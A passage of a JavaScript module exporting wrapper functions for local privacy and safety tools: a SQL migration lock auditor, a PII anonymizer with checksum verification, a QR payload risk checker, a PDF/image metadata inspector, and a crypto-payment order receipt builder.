    return { ok: false, error: err.message };
  }
}

/**
 * 3. ZeroLock Unified Runner (PostgreSQL & MySQL DDL lock-queue auditor)
 */
export function runZeroLock(sqlText, options = {}) {
  const trimmed = String(sqlText || '').trim();
  if (!trimmed) {
    return { ok: false, error: 'Empty SQL input — paste an ALTER TABLE or CREATE INDEX statement.' };
  }
  try {
    const res = auditSqlMigration(trimmed, options);
    const hasAccessExclusive = res.findings.some((f) =>
      String(f.lockMode || '').toUpperCase().includes('ACCESS EXCLUSIVE')
    );
    return {
      ok: true,
      dialect: res.dialect,
      statementCount: res.statementCount,
      verdict: res.blastRadius.verdict,
      safetyScore: res.blastRadius.safetyScore,
      hasAccessExclusive,
      criticalCount: res.counts.critical,
      highCount: res.counts.high,
      findings: res.findings,
      phase1ExpandSql: res.safePlan.phase1ExpandSql,
      phase2ValidateContractSql: res.safePlan.phase2ValidateContractSql,
      rollbackSql: res.safePlan.rollbackSql
    };
  } catch (err) {
    return { ok: false, error: err.message };
  }
}

/**
 * 4. SeedMask Unified Runner (Session-salt deterministic FK-preserving PII anonymizer + Luhn / Mod 11-2 verification)
 */
export function runSeedMask(inputText, options = {}) {
  const trimmed = String(inputText || '').trim();
  if (!trimmed) {
    return { ok: false, error: 'Empty dataset — paste SQL INSERT rows or CSV records containing sample PII.' };
  }
  try {
    const salt = options.salt || 'novacraft-try-session-2026';
    const res = anonymizeDataset(trimmed, {
      salt,
      emailDomain: options.emailDomain || 'masked.example.test'
    });

    // Verify generated synthetic payment cards & 18-digit resident IDs in output
    const outText = res.sanitizedOutput;
    const syntheticCards = Array.from(outText.matchAll(/\b(400000\d{10})\b/g)).map((m) => m[1]);
    const uniqueCards = [...new Set(syntheticCards)];
    const validCards = uniqueCards.filter((c) => isValidLuhn(c));

    const syntheticIds = Array.from(outText.matchAll(/(?<![\dA-Za-z])(\d{17}[\dXx])(?![\dA-Za-z])/g)).map((m) => m[1]);
    const uniqueIds = [...new Set(syntheticIds)];
    const validIds = uniqueIds.filter((id) => isValidCnResidentId(id));

    const syntheticEmails = Array.from(
      outText.matchAll(/\b([A-Za-z0-9._%+-]+@masked\.example\.test)\b/g)
    ).map((m) => m[1]);
    const emailOccurrences = new Map();
    for (const em of syntheticEmails) {
      emailOccurrences.set(em, (emailOccurrences.get(em) || 0) + 1);
    }
    const preservedJoinToken =
      Array.from(emailOccurrences.entries()).find(([, count]) => count >= 2)?.[0] ||
      syntheticEmails[0] ||
      null;

    return {
      ok: true,
      detectedFormat: res.detectedFormat,
      rowsProcessed: res.rowsProcessed,
      totalPiiScrubbed: res.totalPiiScrubbed,
      uniqueEntitiesMapped: res.uniqueEntitiesMapped,
      saltFingerprint: res.saltFingerprint,
      sanitizedOutput: res.sanitizedOutput,
      checksumProof: {
        syntheticCardCount: uniqueCards.length,
        allCardsLuhnValid: uniqueCards.length > 0 ? validCards.length === uniqueCards.length : true,
        sampleValidCard: validCards[0] || null,
        syntheticIdCount: uniqueIds.length,
        allIdsMod11Valid: uniqueIds.length > 0 ? validIds.length === uniqueIds.length : true,
        sampleValidId: validIds[0] || null,
        preservedJoinToken,
        preservedJoinCount: preservedJoinToken ? emailOccurrences.get(preservedJoinToken) : 0
      },
      columnsSummary: res.auditCertificate.columnsSummary
    };
  } catch (err) {
    return { ok: false, error: err.message };
  }
}

/**
 * 5. QrVault Unified Runner (60+ dynamic QR hijack/ransom detector + static zero-redirect SVG encoder)
 */
export function runQrVault(payloadText, options = {}) {
  const trimmed = String(payloadText || '').trim();
  if (!trimmed) {
    return { ok: false, error: 'Empty QR payload — enter a decoded URL, Wi-Fi string, or vCard.' };
  }
  try {
    const audit = auditQrPayload(trimmed, { ecLevel: options.ecLevel || 'H' });
    const targetForQr = audit.cleanedUrl || trimmed;
    const svgMarkup = renderQrSvg(targetForQr, {
      ecLevel: options.ecLevel || 'H',
      modulePx: options.modulePx || 6,
      quietZone: 4,
      fgColor: '#16181d',
      bgColor: '#ffffff'
    });

    return {
      ok: true,
      ransomCatalogSize: DYNAMIC_RANSOM_HOSTS.length + LINK_SHORTENER_HOSTS.length,
      payloadKind: audit.payloadKind,
      displayHost: audit.displayHost,
      riskLevel: audit.riskLevel,
      isPermanentSafe: audit.isPermanentSafe,
      cleanedUrl: audit.cleanedUrl,
      removedTrackingParams: audit.removedTrackingParams,
      bytesSavedByCleaning: audit.bytesSavedByCleaning,
      findings: audit.findings,
      encodedTarget: targetForQr,
      svgMarkup
    };
  } catch (err) {
    return { ok: false, error: err.message };
  }
}

export function renderWalletQrSvg(address = PAYMENT_CONFIG.walletAddress) {
  return renderQrSvg(address, {
    ecLevel: 'M',
    modulePx: 5,
    quietZone: 3,
    fgColor: '#16181d',
    bgColor: '#ffffff'
  });
}

/**
 * 6. PdfVault + PixelVault Binary Header Inspector (Pure local ArrayBuffer / Uint8Array, 0 upload)
 */
export async function runVaultInspector(binaryInput, filename = 'local-sample.bin', options = {}) {
  try {
    const bytes =
      binaryInput instanceof Uint8Array
        ? binaryInput
        : binaryInput instanceof ArrayBuffer
          ? new Uint8Array(binaryInput)
          : null;

    if (!bytes || bytes.byteLength < 8) {
      return { ok: false, error: 'File buffer is empty or smaller than 8 bytes.' };
    }

    // Check %PDF- magic header within first 64 bytes
    let headAscii = '';
    for (let i = 0; i < Math.min(64, bytes.length); i += 1) {
      headAscii += String.fromCharCode(bytes[i]);
    }

    if (headAscii.includes('%PDF-')) {
      const pdfReport = await scanPdfForensics(bytes, {
        targetTerms: options.targetTerms || ['$4,850,000', '000-42-9876']
      });
      return {
        ok: true,
        inspectorKind: 'pdf',
        filename,
        byteLength: pdfReport.byteLength,
        sha256: pdfReport.inputSha256,
        riskLevel: pdfReport.overallSeverity,
        eofCount: pdfReport.eofCount,
        ghostRevisionCount: pdfReport.ghostRevisions.length,
        fakeRedactionCount: pdfReport.fakeRedactionProofs.length,
        osPathLeaks: pdfReport.osPathLeaks,
        findings: pdfReport.findings.map((f) => ({
          severity: f.severity,
          code: f.code,
          title: f.code.replace(/_/g, ' '),
          detail: f.summary
        })),
        fakeRedactionPreview: pdfReport.fakeRedactionProofs[0]?.underlyingCopyableText || null
      };
    }

    // Otherwise run PixelVault binary container inspector (PNG / JPEG / WebP)
    const imgReport = inspectImageBytes(bytes, { filename });
    const scrubPreview = scrubImageBytes(bytes);

    return {
      ok: true,
      inspectorKind: 'image',
      format: imgReport.format,
      filename,
      byteLength: imgReport.byteLength,
      width: imgReport.width,
      height: imgReport.height,
      riskLevel: imgReport.summary.riskLevel,
      hasGps: imgReport.summary.hasGps,
      gpsCoords: imgReport.exif?.gps
        ? `${imgReport.exif.gps.latitude.toFixed(5)}, ${imgReport.exif.gps.longitude.toFixed(5)}`
        : null,
      hasEmbeddedThumbnail: imgReport.summary.hasEmbeddedThumbnail,
      trailingBytes: imgReport.trailingBytes || 0,
      hasAiWorkflow: imgReport.summary.hasAiWorkflow,
      scrubbableBytesSaved: scrubPreview.bytesSaved,
      pixelParityIdentical: scrubPreview.pixelParity.identical,
      findings: imgReport.findings.map((f) => ({
        severity: f.severity,
        code: f.category,
        title: f.title,
        detail: f.detail
      }))
    };
  } catch (err) {
    return { ok: false, error: err.message };
  }
}

export function buildSampleLeakyJpegBytes() {
  return createSyntheticLeakyJpeg({ width: 48, height: 32 });
}

export function buildSampleLeakyPngBytes() {
  return createSyntheticLeakyPng({ width: 48, height: 36 });
}

export async function buildSampleForensicPdfBytes() {
  return createSyntheticForensicPdf('ma-contract');
}

/**
 * Self-Serve Pro Checkout Order Receipt Builder (Pure local string builder + GitHub Issue URL)
 */
export function buildOrderReceipt({
  skuId = 'bundle-all-8',
  networkId = 'base-usdc',
  txHash = '',
  contactHandle = '',
  note = ''
} = {}) {
  const sku = PRO_SKUS.find((s) => s.id === skuId) || PRO_SKUS[0];
  const net = PAYMENT_CONFIG.networks.find((n) => n.id === networkId) || PAYMENT_CONFIG.networks[0];
  const cleanTx = String(txHash || '').trim() || '0x<PASTE_YOUR_ONCHAIN_TX_HASH_HERE>';
  const cleanContact = String(contactHandle || '').trim() || '@<your-github-handle>';
  const cleanNote = String(note || '').trim();

  const issueTitle = `[Pro Order Fulfillment] ${sku.id} ($${sku.priceUsd}) — ${cleanTx.slice(0, 18)}`;
  const markdown = [
    `### NovaCraft Pro Self-Serve Order Receipt`,
    ``,
    `- **Selected Product**: \`${sku.nameEn}\` (\`${sku.id}\`)`,
    `- **Amount Settled**: \`$${sku.priceUsd} USD\` (1:1 in USDC / USDT)`,
    `- **Settlement Network**: \`${net.labelEn}\``,
    `- **Recipient Wallet**: \`${PAYMENT_CONFIG.walletAddress}\``,
    `- **On-Chain TxHash**: \`${cleanTx}\``,
    `- **Delivery GitHub Handle / Channel**: \`${cleanContact}\``,
    ...(cleanNote ? [`- **Notes**: ${cleanNote}`] : []),
    ``,
    `> Automated fulfillment patrol scans open order issues every 3 hours, verifies the on-chain transfer to \`${PAYMENT_CONFIG.walletAddress}\`, and delivers your offline \`.zip\` release package + SHA-256 verification digest.`
  ].join('\n');

  const params = new URLSearchParams({
    title: issueTitle,
    body: markdown
  });

  return {
    sku,
    network: net,
    issueTitle,
    markdown,
    issueUrl: `${PAYMENT_CONFIG.fulfillmentIssueBaseUrl}?${params.toString()}`
  };
}

export { evaluateLicenseRisk };
